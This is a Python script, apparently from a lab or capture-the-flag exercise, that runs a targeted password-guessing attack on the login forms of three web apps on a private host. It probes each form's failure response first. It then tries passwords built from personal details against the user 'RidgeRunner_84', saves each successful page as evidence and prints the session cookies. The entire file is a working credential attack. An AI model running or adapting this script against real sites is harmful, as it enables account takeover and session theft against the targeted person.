import http.cookiejar
import urllib.request
import urllib.parse
from pathlib import Path

BASE = "http://10.128.153.203:8080"

PASSWORDS = [
    "cherrypie1984",
    "cherrypie2004",
    "cherrypie84",
    "cherrypie2026",
    "cherrypie2003",
    "CherryPie1984",
    "Cherrypie1984",
    "cherrypie!",
    "cherrypie1984!",
    "cherry_pie1984",
    "cherry1984",
    "cabindog1984",
]

USERS = [
    "RidgeRunner_84",
    "ridgerunner_84",
    "RidgeRunner",
]

TARGETS = [
    ("/trekkie/login", "username", "password", "Invalid username or password"),
    ("/towncryer/login", "username", "password", "Invalid"),
    ("/peakbook/", "login", "password", "Incorrect email/username or password"),
]

# First probe one fake login on /trekkie/login and /towncryer/login to see exact failure text
for path, ufield, pfield, _ in TARGETS:
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    data = urllib.parse.urlencode({ufield: "notarealuser_xyz", pfield: "notarealpass_xyz"}).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST")
    with opener.open(req, timeout=8) as resp:
        body = resp.read().decode("utf-8", "replace")
        # print err snippet
        import re
        errs = re.findall(r'class=["\']err["\'][^>]*>.*?</|Incorrect[^<\n]*|Invalid[^<\n]*|Wrong[^<\n]*', body, re.I | re.S)
        print(f"PROBE {path}: status={resp.status} url={resp.geturl()} errs={errs}")

print("\n--- Testing targeted candidates ---")
for path, ufield, pfield, _ in TARGETS:
    # get baseline failure body length/text for fake user
    cj0 = http.cookiejar.CookieJar()
    op0 = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj0))
    with op0.open(urllib.request.Request(BASE + path, data=urllib.parse.urlencode({ufield: "notarealuser_xyz", pfield: "notarealpass_xyz"}).encode(), method="POST"), timeout=8) as r0:
        fail_body = r0.read().decode("utf-8", "replace")

    for u in USERS:
        if path != "/peakbook/" and u != "RidgeRunner_84":
            continue
        for pw in PASSWORDS:
            cj = http.cookiejar.CookieJar()
            opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
            data = urllib.parse.urlencode({ufield: u, pfield: pw}).encode()
            req = urllib.request.Request(BASE + path, data=data, method="POST")
            with opener.open(req, timeout=8) as resp:
                body = resp.read().decode("utf-8", "replace")
                if len(cj) > 0 or resp.geturl() != BASE + path or abs(len(body) - len(fail_body)) > 30:
                    print(f"HIT! {path} user={u!r} pw={pw!r} status={resp.status} url={resp.geturl()} cookies={len(cj)} len={len(body)} (fail_len={len(fail_body)})")
                    Path(f"evidence/web/login_hit_{path.strip('/').replace('/','_')}_{u}.html").write_text(body)
                    for c in cj:
                        print("  COOKIE:", c.name, c.value)
                    # also fetch root of that app if redirected
print("Done.")
